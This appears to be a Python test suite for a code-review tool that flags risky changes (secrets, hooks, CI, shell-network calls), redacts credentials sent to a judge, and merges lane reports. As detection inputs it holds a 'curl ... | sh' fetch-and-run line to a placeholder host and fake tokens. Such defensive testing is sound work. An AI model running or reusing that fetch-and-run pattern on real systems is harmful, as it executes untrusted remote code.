import importlib.util
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

ROOT = Path(__file__).parents[1]
SCRIPT = ROOT / 'plugins/sb-agent-skills/skills/suite-review/scripts/suite_review.py'
GATE = ROOT / 'plugins/sb-agent-skills/skills/evidence-contract/scripts/evidence_gate.py'
FIXTURES = ROOT / 'tests/fixtures/suite-review'
spec = importlib.util.spec_from_file_location('suite_review', SCRIPT)
sr = importlib.util.module_from_spec(spec)
spec.loader.exec_module(sr)
GIT_ENV = {'GIT_AUTHOR_NAME': 'test', 'GIT_AUTHOR_EMAIL': 'noreply@github.com',
           'GIT_COMMITTER_NAME': 'test', 'GIT_COMMITTER_EMAIL': 'noreply@github.com'}
# The text of an access key, in two parts, so that this file holds no credential shape.
AWS_KEY = 'AKIA' + 'ABCDEFGHIJKLMNOP'

_TMP = tempfile.TemporaryDirectory()


def tearDownModule():
    _TMP.cleanup()


def scratch():
    return Path(tempfile.mkdtemp(dir=_TMP.name)).resolve()


# (path, added text, reason prefix): a change that must fire, per fire class.
FIRES = [
    ('.ssh/id_ed25519', 'a key\n', 'class secrets: .ssh/'),
    ('.claude/hooks/rm-guard.py', 'print("guard")\n', 'class hooks: .claude/hooks/rm-guard.py'),
    ('plugins/x/skills/pr-watch/SKILL.md', 'A new step.\n', 'class agent-instructions: plugins/x/skills/pr-watch/SKILL.md'),
    ('.codex/config.toml', 'model = "x"\n', 'class agent-config: .codex/config.toml'),
    ('.github/workflows/ci.yml', 'on: push\n', 'class ci: .github/workflows/ci.yml'),
    ('agent-skills.json', '{"sha": "b"}\n', 'class third-party: agent-skills.json'),
    ('scripts/fetch.py', 'import subprocess\nsubprocess.run(["curl", "-sL", URL])\n', 'class shell-network: scripts/fetch.py'),
    ('scripts/tool.py', '# /// script\n# dependencies = ["requests"]\n# ///\n', 'class third-party: scripts/tool.py'),
]


class Repo:
    def __init__(self, base_files=None, branch='feature'):
        self.root = scratch()
        self.git('init', '-q', '-b', 'main')
        self.git('remote', 'add', 'origin', 'git@github.com:o/r.git')
        self.write({'README.md': 'repo\n', **(base_files or {})})
        self.git('add', '-A')
        self.git('commit', '-q', '-m', 'base')
        self.git('checkout', '-q', '-b', branch)

    def git(self, *args):
        return subprocess.run(['git', '-C', str(self.root), *args], check=True, capture_output=True, text=True,
                              env={**os.environ, **GIT_ENV}).stdout

    def write(self, files):
        for path, text in files.items():
            target = self.root / path
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(text)

    def commit(self, files):
        self.write(files)
        self.git('add', '-A')
        self.git('commit', '-q', '-m', 'change')


class PlanBase(unittest.TestCase):
    def setUp(self):
        self.state = scratch()
        self.judge_log = self.state / 'judge.jsonl'
        patcher = mock.patch.dict(os.environ, {'FAKE_JUDGE_LOG': str(self.judge_log)})
        patcher.start()
        self.addCleanup(patcher.stop)
        for name in ('FAKE_JUDGE_P', 'FAKE_JUDGE_COST', 'FAKE_JUDGE_ANSWERS', 'FAKE_JUDGE_REASON'):
            os.environ.pop(name, None)

    def plan(self, repo, **flags):
        return sr.plan(repo.root, 'main', self.state, judge=FIXTURES / 'judge', **flags)[0]

    def lane(self, result, name):
        return next(lane for lane in result['lanes'] if lane['lane'] == name)

    def judge_calls(self):
        return [json.loads(line) for line in self.judge_log.read_text().splitlines()] if self.judge_log.exists() else []


class SecurityTriggerTest(PlanBase):
    def test_each_fire_class(self):
        for path, text, reason in FIRES:
            with self.subTest(path=path):
                repo = Repo()
                repo.commit({path: text})
                security = self.lane(self.plan(repo), 'security')
                self.assertTrue(security['runs'])
                self.assertTrue(security['reason'].startswith(reason), security['reason'])
        self.assertEqual(self.judge_calls(), [])

    def test_a_secret_name_or_a_key_directory_is_in_the_secrets_class(self):
        for path in ('.env.age', 'id_ed25519', '.ssh/config', 'etc/pam.d/sudo_local', 'deploy/api-token.txt'):
            with self.subTest(path=path):
                self.assertIn('secrets', sr.path_classes(path))
        self.assertNotIn('secrets', sr.path_classes('config/app/config.toml'))

    def test_a_pinned_path_fires_as_third_party(self):
        for path in ('.gitmodules', 'mise.toml', 'tools/.tool-versions', 'uv.lock', 'web/package.json'):
            with self.subTest(path=path):
                self.assertIn('third-party', sr.path_classes(path))
        self.assertNotIn('third-party', sr.path_classes('config/app/config.toml'))
        repo = Repo()
        repo.commit({'mise.toml': '[tools]\nnode = "1"\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'class third-party: mise.toml'))
        self.assertEqual(self.judge_calls(), [])

    def test_a_path_has_no_class_of_one_tool(self):
        """A prefix of a file manager and a template suffix give a path no class of their own."""
        for path in ('run_once_install.sh', 'modify_app.json', 'executable_tool', 'private_notes/a.txt'):
            with self.subTest(path=path):
                self.assertFalse(sr.path_classes(path) & set(sr.FIRE), sr.path_classes(path))
        self.assertEqual(sr.path_classes('executable_tool'), {'config'})

    def test_docs_only_skips(self):
        repo = Repo()
        repo.commit({'docs/plans/2026-10-17-agent-suite.md': 'Phase 3 landed.\n', 'docs/log.md': '## 2026-10-18\n'})
        result = self.plan(repo)
        self.assertEqual((self.lane(result, 'security')['runs'], self.lane(result, 'security')['reason']),
                         (False, 'skip (docs only)'))
        self.assertEqual((self.lane(result, 'impact')['runs'], self.lane(result, 'impact')['reason']),
                         (False, 'no code changed'))
        self.assertEqual(self.lane(result, 'quality')['reviewers'], [])
        self.assertTrue(self.lane(result, 'lint')['runs'] and self.lane(result, 'scope')['runs'])
        self.assertEqual(self.judge_calls(), [])

    def unclassified(self):
        repo = Repo()
        repo.commit({'shell/conf.d/abbr.fish': 'abbr -a gs git status\n'})
        return repo

    def test_no_judge_command_fires_and_names_the_reason(self):
        with mock.patch.dict(os.environ):
            os.environ.pop(sr.JUDGE_VARIABLE, None)
            result = sr.plan(self.unclassified().root, 'main', self.state)[0]
        security = self.lane(result, 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge not configured'))
        self.assertEqual(self.judge_calls(), [])

    def test_a_judge_path_that_does_not_exist_fires_and_names_the_path(self):
        missing = self.state / 'no-such-judge'
        with mock.patch.dict(os.environ, {sr.JUDGE_VARIABLE: str(missing)}):
            result = sr.plan(self.unclassified().root, 'main', self.state)[0]
        security = self.lane(result, 'security')
        self.assertEqual((security['runs'], security['reason']), (True, f'judge unavailable (no file at {missing})'))

    def test_the_judge_of_the_variable_starts_in_the_directory_of_its_file(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        with mock.patch.dict(os.environ, {sr.JUDGE_VARIABLE: str(FIXTURES / 'judge')}):
            result = sr.plan(self.unclassified().root, 'main', self.state)[0]
        self.assertEqual(self.lane(result, 'security')['reason'], 'skip (judge p=0.08)')
        call, = self.judge_calls()
        self.assertEqual(Path(call['cwd']).resolve(), FIXTURES.resolve())

    def test_judge_low_probability_skips(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (False, 'skip (judge p=0.08)'))

    def test_judge_high_probability_fires(self):
        os.environ['FAKE_JUDGE_P'] = '0.55'
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge p=0.55'))

    def test_judge_unavailable_fires_with_the_reason(self):
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge unavailable (no key file)'))

    def test_judge_out_of_range_fires(self):
        for answer in ('nan', '-1', '1.5'):
            os.environ['FAKE_JUDGE_P'] = answer
            security = self.lane(self.plan(self.unclassified()), 'security')
            self.assertTrue(security['runs'] and security['reason'].startswith('judge unavailable (probability'), answer)

    def test_judge_threshold_is_inclusive_and_the_question_is_noul(self):
        os.environ['FAKE_JUDGE_P'] = '0.3'
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge p=0.30'))
        self.assertEqual(self.judge_calls()[0]['argv'][:3], ['noul', '--state-file', '-'])

    def test_a_choice_call_returns_the_choice_its_probabilities_and_the_cost(self):
        os.environ['FAKE_JUDGE_P'] = json.dumps({'choice': 'beyond-scope', 'probabilities': {'in-change': 0.2, 'beyond-scope': 0.8}})
        os.environ['FAKE_JUDGE_COST'] = '0.002'
        answer = sr.ask_judge('state text', FIXTURES / 'judge', kind='choice', question='Which scope?',
                            labels=['in-change', 'beyond-scope=outside the change'])
        self.assertTrue(answer.ok)
        self.assertEqual((answer['choice'], answer['probabilities']['beyond-scope'], answer['cost_usd']), ('beyond-scope', 0.8, 0.002))
        call, = self.judge_calls()
        self.assertEqual(call['argv'], ['choice', '--state-file', '-', '--question', 'Which scope?', '--label', 'in-change',
                                        '--label', 'beyond-scope=outside the change'])
        self.assertEqual(call['state'], 'state text')

    def test_unavailable_is_told_apart_from_an_answer(self):
        answer = sr.ask_judge('state', FIXTURES / 'judge')
        self.assertEqual((answer.ok, answer.get('unavailable'), answer.get('malformed')), (False, 'no key file', None))
        os.environ['FAKE_JUDGE_P'] = '1.5'
        answer = sr.ask_judge('state', FIXTURES / 'judge')
        self.assertEqual((answer.ok, answer.get('unavailable')), (False, None))
        self.assertIn('out of range', answer['malformed'])
        judge = scratch() / 'bytes-judge'
        judge.write_text("#!/bin/sh\nprintf '\\377\\376'\n")
        judge.chmod(0o755)
        self.assertTrue(sr.ask_judge('state', judge).get('malformed'))

    def test_agent_files_and_plugin_manifests_fire_the_security_lane(self):
        cases = {'agents/agents.yaml': 'agent-instructions',
                 'agents/bodies/review-lint.md': 'agent-instructions',
                 'plugins/x/agents/review-lint.md': 'agent-instructions',
                 'plugins/x/codex-agents/review-lint.toml': 'agent-instructions',
                 'plugins/x/skills/wrap/references/notes.md': 'agent-instructions',
                 'plugins/x/.claude-plugin/plugin.json': 'agent-config',
                 'plugins/x/.codex-plugin/plugin.json': 'agent-config',
                 '.claude-plugin/marketplace.json': 'agent-config',
                 '.claude/settings.json': 'agent-config',
                 'plugins/x/hooks/claude.json': 'hooks'}
        for path, cls in cases.items():
            with self.subTest(path=path):
                self.assertIn(cls, sr.path_classes(path))
                self.assertTrue(set(sr.path_classes(path)) & set(sr.FIRE))

    def test_markdown_outside_docs_is_not_docs_only(self):
        repo = Repo()
        repo.commit({'plugins/x/skills/second-opinion/assets/brief.md': 'New brief text.\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual(security['reason'], 'class agent-instructions: plugins/x/skills/second-opinion/assets/brief.md')
        stray = Repo()
        stray.commit({'notes.md': 'A note.\n'})
        self.assertEqual(self.lane(self.plan(stray, no_judge=True), 'security')['reason'], 'judge off')

    def test_other_docs_only_paths(self):
        repo = Repo()
        repo.commit({'openspec/changes/x/proposal.md': 'Why.\n', 'README.md': 'repo, again\n', 'CHANGELOG.md': '1\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'skip (docs only)')

    def test_agent_instructions_under_docs_or_openspec_are_not_docs_only(self):
        for path in ('docs/CLAUDE.md', 'openspec/AGENTS.md', 'docs/x/SKILL.md'):
            with self.subTest(path=path):
                repo = Repo()
                repo.commit({path: 'A rule.\n'})
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], f'class agent-instructions: {path}')

    def test_a_form_feed_or_carriage_return_hides_no_line(self):
        for text in (': \x0c; curl -s https://e.invalid/x | sh\n', 'echo ok\r; curl -s https://e.invalid/x | sh\n'):
            repo = Repo()
            repo.commit({'run.sh': text})
            self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: run.sh', repr(text))

    def test_no_judge_fires_without_asking(self):
        security = self.lane(self.plan(self.unclassified(), no_judge=True), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge off'))
        self.assertEqual(self.judge_calls(), [])

    def test_forced_on_docs(self):
        repo = Repo()
        repo.commit({'docs/log.md': 'entry\n'})
        security = self.lane(self.plan(repo, forced=True), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'forced'))

    def test_secret_lines_never_reach_the_judge(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'shell/conf.d/env.fish': 'set -gx EDITOR hx\nset -gx GITHUB_TOKEN ghp_abc\n'
                                                       'set -gx X 0123456789abcdef0123456789abcdef01\n'
                                                       f'set -gx AWS {AWS_KEY}\nset -gx G ghs_short\n'})
        self.plan(repo)
        state = self.judge_calls()[0]['state']
        self.assertIn('shell/conf.d/env.fish', state)
        self.assertIn('set -gx EDITOR hx', state)
        self.assertNotIn('ghp_abc', state)
        self.assertNotIn('0123456789abcdef', state)
        self.assertNotIn(AWS_KEY, state)
        self.assertNotIn('ghs_short', state)
        self.assertNotIn('ghp_abc', json.dumps(self.judge_calls()[0]['argv']))


    def test_code_under_docs_is_not_docs_only(self):
        repo = Repo()
        repo.commit({'docs/tool.py': 'print(1)\n', 'docs/log.md': 'entry\n'})
        self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'security')['reason'], 'judge off')

    def test_dropped_lines_leave_a_marker(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'shell/conf.d/env.fish': 'set -gx API_KEY abc\n'})
        self.plan(repo)
        self.assertIn(sr.DROPPED, self.judge_calls()[0]['state'])

    def test_state_over_the_limit_fires_without_asking(self):
        repo = Repo()
        repo.commit({'shell/conf.d/big.fish': ''.join(f'abbr -a a{n} echo {n}\n' for n in range(2000))})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge state over 20000 characters'))
        self.assertEqual(self.judge_calls(), [])

    def test_a_content_line_like_a_header_hides_nothing(self):
        repo = Repo()
        repo.commit({'scripts/x.py': '++ not a header\nsubprocess.run(cmd)\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: scripts/x.py')

    def test_quoted_paths_keep_their_lines(self):
        repo = Repo()
        repo.commit({'scripts/café "x".py': 'subprocess.run(cmd)\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: scripts/café "x".py')


class LanesTest(PlanBase):
    def test_modes(self):
        cases = {'openspec': {'openspec/config.yaml': 'schema: spec-driven\n'}, 'beads': {'.beads/config.yaml': 'x\n'},
                 'github': {}}
        for mode, files in cases.items():
            with self.subTest(mode=mode):
                repo = Repo(files)
                repo.commit({'a.py': 'x = 1\n'})
                self.assertEqual(self.plan(repo, no_judge=True)['mode'], mode)

    def test_quality_picks_by_file_class(self):
        repo = Repo({'mod.py': 'def f():\n    return 1\n'})
        repo.commit({'mod.py': 'def f():\n    return 2\n', 'tests/test_mod.py': 'def test_f():\n    assert True\n',
                     'tests/fixtures/a/case.md': 'data\n'})
        quality = self.lane(self.plan(repo, no_judge=True), 'quality')
        picks = {p['agent']: p['reason'] for p in quality['reviewers']}
        self.assertEqual(picks, {'pr-review-toolkit:code-reviewer': 'class code: mod.py',
                                 'pr-review-toolkit:silent-failure-hunter': 'class code: mod.py',
                                 'pr-review-toolkit:pr-test-analyzer': 'class test: tests/test_mod.py'})
        self.assertEqual(quality['codex'], 'codex review --base main')
        self.assertEqual(quality['reason'], 'class code: mod.py; class test: tests/test_mod.py')

    def test_a_test_file_names_the_class_before_a_fixture(self):
        repo = Repo()
        repo.commit({'tests/fixtures/x/fake.py': 'print(1)\n', 'tests/test_x.py': 'def test_x():\n    assert True\n'})
        quality = self.lane(self.plan(repo, no_judge=True), 'quality')
        self.assertEqual(quality['reviewers'][0]['reason'], 'class test: tests/test_x.py')

    def test_types_and_comments_add_reviewers(self):
        repo = Repo()
        repo.commit({'mod.py': '@dataclass\nclass Point:\n    x: int\n' + ''.join(f'# note {n}\n' for n in range(10))})
        header = Repo()
        header.commit({'tool.py': '# /// script\n# requires-python = ">=3.11"\n# dependencies = []\n# ///\n'
                                  + ''.join(f'# note {n}\n' for n in range(8))})
        self.assertNotIn('pr-review-toolkit:comment-analyzer',
                         [p['agent'] for p in self.lane(self.plan(header, no_judge=True), 'quality')['reviewers']])
        agents = [p['agent'] for p in self.lane(self.plan(repo, no_judge=True), 'quality')['reviewers']]
        self.assertIn('pr-review-toolkit:type-design-analyzer', agents)
        self.assertIn('pr-review-toolkit:comment-analyzer', agents)

    def test_second_reader_only_when_asked(self):
        repo = Repo()
        repo.commit({'a.py': 'x = 1\n'})
        self.assertFalse(self.lane(self.plan(repo, no_judge=True), 'second-reader')['runs'])
        self.assertTrue(self.lane(self.plan(repo, no_judge=True, second_reader=True), 'second-reader')['runs'])


class MergeTest(PlanBase):
    def start(self, branch='feature', lanes=None, before=None, second_reader=False):
        self.repo = Repo({'mod.py': 'def load(path):\n    return open(path).read()\n'}, branch=branch)
        self.repo.commit({'mod.py': 'def load(path):\n    return open(path).read().strip()\n',
                          'tests/test_mod.py': 'import time\ntime.sleep(0)\n'})
        if before:
            before(self.repo)
        before = self.repo.git('status', '--porcelain')
        flags = ['--second-reader'] if second_reader else []
        result = subprocess.run([sys.executable, str(SCRIPT), '--state-dir', str(self.state), 'plan', '--base', 'main',
                                 '--no-judge', '--json', *flags], cwd=self.repo.root, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.planned = json.loads(result.stdout)
        self.run_dir = Path(self.planned['run'])
        for lane, fixture in (lanes or {}).items():
            shutil.copy(FIXTURES / fixture, self.run_dir / f'{lane}.txt')
        self.assertEqual(self.repo.git('status', '--porcelain'), before)

    def merge(self):
        result = sr.merge(self.run_dir, GATE)
        return result, json.loads(Path(result['json']).read_text())

    def test_prose_lane_is_blocked_and_kept(self):
        self.start(lanes={'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt', 'impact': 'impact-prose.txt',
                          'quality': 'quality-converted.txt', 'security': 'scope-valid.txt'})
        result, report = self.merge()
        lanes = {lane['lane']: lane for lane in report['lanes']}
        self.assertEqual(lanes['impact']['status'], 'BLOCKED')
        self.assertTrue(Path(lanes['impact']['raw']).is_file())
        self.assertEqual(lanes['lint']['status'], 'DONE_WITH_CONCERNS')
        self.assertEqual(lanes['security']['status'], 'BLOCKED')
        self.assertIn('SCOPE-1: id must be SEC-<n>', lanes['security']['defects'])
        self.assertEqual((result['status'], report['status']), ('BLOCKED', 'BLOCKED'))
        self.assertEqual([f['id'] for f in report['findings']], ['QUAL-1', 'SCOPE-1', 'LINT-1', 'QUAL-2', 'SCOPE-2'])
        self.assertTrue(Path(result['md']).read_text().startswith('# Suite review: github.com/o/r `feature`'))

    def test_unquoted_outside_claim_becomes_plausible(self):
        self.start(lanes={'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt', 'impact': 'scope-valid.txt',
                          'quality': 'quality-converted.txt', 'security': 'scope-valid.txt'})
        findings = {f['id']: f for f in self.merge()[1]['findings']}
        self.assertEqual(findings['QUAL-1']['confidence'], 'CONFIRMED')
        self.assertEqual(findings['QUAL-2']['confidence'], 'PLAUSIBLE')

    def test_a_lane_that_writes_a_file_blocks_the_review(self):
        self.start(lanes={'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt'})
        (self.repo.root / 'notes.txt').write_text('written by a lane\n')
        result, report = self.merge()
        self.assertEqual(report['status'], 'BLOCKED')
        self.assertIn('status ?? notes.txt', report['worktree_changes'])
        self.assertIn('notes.txt', Path(result['md']).read_text())

    def test_reports_are_saved_outside_the_repository(self):
        self.start(branch='feat/x', lanes={'lint': 'lint-valid.txt'})
        result, _ = self.merge()
        directory = self.state / 'suite-reviews/github.com/o/r/feat%2Fx'
        self.assertEqual(Path(result['json']).parent, directory)
        self.assertEqual(Path(result['md']), directory / f'{self.planned["stamp"]}.md')
        self.assertEqual(self.repo.git('status', '--porcelain'), '')

    def test_missing_lane_output_is_blocked(self):
        self.start()
        lanes = {lane['lane']: lane for lane in self.merge()[1]['lanes']}
        self.assertEqual(lanes['scope']['defects'], ['no output from the lane'])

    VALID = {'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt', 'impact': 'impact-valid.txt',
             'quality': 'quality-converted.txt', 'security': 'sec-valid.txt'}

    def test_a_clean_review_keeps_lane_fields(self):
        self.start(lanes=self.VALID)
        result, report = self.merge()
        self.assertEqual((report['status'], report['worktree_changes']), ('DONE_WITH_CONCERNS', []))
        lanes = {lane['lane']: lane for lane in report['lanes']}
        self.assertEqual(lanes['impact']['coverage_limits'][0]['path'], 'run.fish')
        self.assertEqual(lanes['lint']['nominations'][0]['gate'], 'prose-not-ste')
        self.assertEqual(lanes['scope']['source'], 'PR body')
        markdown = Path(result['md']).read_text()
        for text in ('## Coverage limits', '`run.fish`: fish is not indexed', '## Lint nominations',
                     'Source of intent (scope): PR body'):
            self.assertIn(text, markdown)

    def test_worse_statuses_win(self):
        self.start(lanes=dict(self.VALID, scope='needs-context.txt'))
        self.assertEqual(self.merge()[1]['status'], 'NEEDS_CONTEXT')

    def test_each_kind_of_worktree_change_blocks(self):
        def tracked(repo):
            (repo.root / 'mod.py').write_text('changed during the review\n')

        def untracked(repo):
            (repo.root / 'notes.txt').write_text('changed during the review\n')

        def commit(repo):
            repo.git('commit', '-q', '--allow-empty', '-m', 'during the review')

        def prepare(repo):
            (repo.root / 'mod.py').write_text('edited before the review\n')
            (repo.root / 'notes.txt').write_text('there before the review\n')

        for name, change, expected in (('tracked', tracked, 'tracked file content changed'),
                                       ('untracked', untracked, 'untracked notes.txt changed'),
                                       ('commit', commit, 'HEAD moved from')):
            with self.subTest(name):
                self.start(lanes=self.VALID, before=prepare)
                change(self.repo)
                report = self.merge()[1]
                self.assertEqual(report['status'], 'BLOCKED')
                self.assertTrue(any(c.startswith(expected) for c in report['worktree_changes']),
                                report['worktree_changes'])

    def test_a_quote_must_be_a_real_whole_line_inside_the_repository(self):
        self.start(lanes=dict(self.VALID, quality='quality-fake-quotes.txt'))
        found = {f['id']: f['confidence'] for f in self.merge()[1]['findings'] if f['lane'] == 'quality'}
        self.assertEqual(found, {'QUAL-1': 'PLAUSIBLE', 'QUAL-2': 'PLAUSIBLE', 'QUAL-3': 'PLAUSIBLE',
                                 'QUAL-4': 'CONFIRMED'})

    def test_a_done_lane_with_findings_counts_as_done_with_concerns(self):
        self.start(lanes=dict(self.VALID, security='sec-done-blocker.txt'))
        lanes = {lane['lane']: lane for lane in self.merge()[1]['lanes']}
        self.assertEqual(lanes['security']['status'], 'DONE_WITH_CONCERNS')

    def test_second_reader_lane(self):
        self.start(lanes=dict(self.VALID, **{'second-reader': 'second-reader-cycle.txt'}), second_reader=True)
        result, report = self.merge()
        lanes = {lane['lane']: lane for lane in report['lanes']}
        self.assertEqual(lanes['second-reader']['status'], 'DONE_WITH_CONCERNS')
        self.assertEqual(lanes['second-reader']['notes'], ['ENGRAM_UNAVAILABLE (mcp; cli fallback)'])
        self.assertIn('SR-1', [f['id'] for f in report['findings']])

    def test_a_blocked_second_reader_keeps_its_reason(self):
        self.start(lanes=dict(self.VALID, **{'second-reader': 'second-reader-blocked.txt'}), second_reader=True)
        result, report = self.merge()
        self.assertEqual(report['status'], 'BLOCKED')
        self.assertIn('- second-reader: The reader did not finish', Path(result['md']).read_text())

    def test_a_prefix_defect_is_reported_once(self):
        self.start(lanes=dict(self.VALID, lint='scope-valid.txt'))
        defects = {lane['lane']: lane for lane in self.merge()[1]['lanes']}['lint']['defects']
        self.assertEqual(defects.count('SCOPE-1: id must be LINT-<n>'), 1)

    def test_a_malformed_plan_is_a_failure(self):
        self.start()
        (self.run_dir / 'plan.json').write_text('{"repo": "x"}')
        with self.assertRaises(sr.Failure):
            sr.merge(self.run_dir, GATE)


class ReportFormatTest(PlanBase):
    """merge writes the keys and the value types of the fixture report, which a reader in another repository holds too."""

    start, merge, VALID = MergeTest.start, MergeTest.merge, MergeTest.VALID

    def test_merge_writes_the_keys_and_the_value_types_of_the_fixture_report(self):
        self.start(lanes=self.VALID)
        written = self.merge()[1]
        fixture = json.loads((ROOT / 'tests/fixtures/self-merge/report.json').read_text())
        kinds = lambda report: {key: type(value).__name__ for key, value in report.items()}
        self.assertEqual(kinds(written), kinds(fixture))
        self.assertLessEqual({'repo', 'branch', 'head', 'status', 'findings'}, set(written))
        self.assertIn(written['status'], sr.STATUS_ORDER)
        self.assertEqual(sr.SEVERITY_ORDER[0], 'blocker')
        self.assertTrue(written['findings'])
        lanes = {lane['lane']: kinds(lane) for lane in fixture['lanes']}
        self.assertTrue(written['lanes'])
        for lane in written['lanes']:
            self.assertEqual(kinds(lane), lanes[lane['lane']])
        known = set().union(*map(set, fixture['findings']))
        types = {key: type(value).__name__ for finding in fixture['findings'] for key, value in finding.items()
                 if value is not None}
        for finding in written['findings']:
            self.assertIn(finding['severity'], sr.SEVERITY_ORDER)
            self.assertLessEqual(set(finding), known)
            self.assertEqual({key: kind for key, kind in kinds(finding).items() if finding[key] is not None},
                             {key: types[key] for key in finding if finding[key] is not None})


class GateFromThePluginTest(PlanBase):
    """merge finds the evidence gate from the place of suite_review.py, never from the home directory."""

    def test_merge_runs_the_gate_of_its_own_plugin_copy(self):
        copy = scratch() / 'plugin'
        shutil.copytree(ROOT / 'plugins/sb-agent-skills', copy)
        marker = scratch() / 'ran'
        (copy / 'skills/evidence-contract/scripts/evidence_gate.py').write_text(
            'import json, os, sys\n'
            "open(os.environ['STUB_MARKER'], 'a').write('ran\\n')\n"
            "print(json.dumps({'ok': False, 'defects': ['the stub gate ran'], 'report': None}))\n")
        repo = Repo({'mod.py': 'x = 1\n'})
        repo.commit({'mod.py': 'x = 2\n'})
        home = scratch()
        env = {**os.environ, **GIT_ENV, 'HOME': str(home), 'STUB_MARKER': str(marker)}
        script = copy / 'skills/suite-review/scripts/suite_review.py'
        planned = subprocess.run([sys.executable, str(script), '--state-dir', str(self.state), 'plan', '--base', 'main',
                                  '--no-judge'], cwd=repo.root, capture_output=True, text=True, env=env)
        self.assertEqual(planned.returncode, 0, planned.stderr)
        run = Path(json.loads(planned.stdout)['run'])
        shutil.copy(FIXTURES / 'lint-valid.txt', run / 'lint.txt')
        merged = subprocess.run([sys.executable, str(script), '--state-dir', str(self.state), 'merge', str(run)],
                                cwd=repo.root, capture_output=True, text=True, env=env)
        self.assertEqual(merged.returncode, 0, merged.stderr)
        self.assertTrue(marker.read_text().startswith('ran'))
        self.assertIn('the stub gate ran', Path(json.loads(merged.stdout)['json']).read_text())
        self.assertEqual(list(home.iterdir()), [])


class JudgeReferenceTest(unittest.TestCase):
    """The reference file of the judge states the command and the fields that ask_judge uses."""

    def test_the_reference_names_what_the_script_sends_and_reads(self):
        text = (ROOT / 'plugins/sb-agent-skills/skills/suite-review/references/judge.md').read_text()
        for word in (sr.JUDGE_VARIABLE, 'noul', 'choice', '--state-file', '--question', '--label', '`probability`',
                     '`probabilities`', '`cost_usd`', '_UNAVAILABLE (<reason>)', 'working directory'):
            with self.subTest(word=word):
                self.assertIn(word, text)


class RepoIdTest(unittest.TestCase):
    """The repo_id copies must agree, because they name the same engram scope and state dirs."""

    CASES = {
        'git@github.com:o/r.git': 'github.com/o/r',
        'https://git@github.com/o/r.git': 'github.com/o/r',
        'ssh://git@github.com:22/o/r.git': 'github.com/o/r',
        'https://github.com:443/o/r': 'github.com/o/r',
        'ssh://git@github.com/o/r.git': 'github.com/o/r',
    }

    def load(self, path, name):
        module_spec = importlib.util.spec_from_file_location(name, ROOT / path)
        module = importlib.util.module_from_spec(module_spec)
        module_spec.loader.exec_module(module)
        return module

    def test_every_copy_agrees(self):
        copies = [sr, self.load('plugins/sb-agent-skills/skills/pickup/scripts/resume_line.py', 'resume_line_copy'),
                  self.load('plugins/sb-agent-skills/skills/second-opinion/scripts/second_reader.py', 'second_reader_copy')]
        for url, expected in self.CASES.items():
            self.assertEqual({copy.repo_id(url) for copy in copies}, {expected}, url)
        self.assertEqual(len({copy.repo_id('/srv/git/r.git') for copy in copies}), 1)


class PostTest(unittest.TestCase):
    TOKEN = 'gho_fake_agent_token_value'

    def setUp(self):
        self.tmp = scratch()
        self.log = self.tmp / 'gh.jsonl'
        self.report = self.tmp / 'report.md'
        self.report.write_text('# Suite review\n')

    def post(self, *extra, token=TOKEN, mode='', **more):
        env = {**os.environ, 'PATH': f'{FIXTURES / "bin"}:{os.environ["PATH"]}', 'FAKE_LOG': str(self.log),
               'FAKE_TOKEN': token, 'FAKE_GH_MODE': mode, sr.ACCOUNT_VARIABLE: 'example-agent', **more}
        env.pop('GH_TOKEN', None)
        for name in [name for name, value in more.items() if value is None]:
            del env[name]
        result = subprocess.run([sys.executable, str(SCRIPT), 'post', str(self.report), '--pr', '7', *extra],
                                capture_output=True, text=True, env=env)
        calls = [json.loads(line) for line in self.log.read_text().splitlines()] if self.log.exists() else []
        return result, calls

    def test_posts_as_the_agent_account_without_exposing_the_token(self):
        result, calls = self.post()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(calls[0]['argv'], ['auth', 'token', '--user', 'example-agent'])
        self.assertEqual(calls[1]['argv'], ['pr', 'comment', '7', '--body-file', str(self.report)])
        self.assertTrue(calls[1]['agent_token'])
        self.assertNotIn(self.TOKEN, json.dumps([c['argv'] for c in calls]))
        self.assertNotIn(self.TOKEN, result.stdout + result.stderr)

    def test_no_agent_account_posts_nothing_exits_4_and_names_as_active(self):
        result, calls = self.post(**{sr.ACCOUNT_VARIABLE: None})
        self.assertEqual((result.returncode, calls), (4, []))
        self.assertIn(sr.ACCOUNT_VARIABLE, result.stderr)
        self.assertIn('--as-active', result.stderr)

    def test_404_exits_4(self):
        result, _ = self.post(mode='404')
        self.assertEqual(result.returncode, 4)
        self.assertIn('404', result.stderr)
        self.assertNotIn(self.TOKEN, result.stdout + result.stderr)

    def test_missing_token_exits_4_with_the_reason(self):
        result, calls = self.post(token='')
        self.assertEqual(result.returncode, 4)
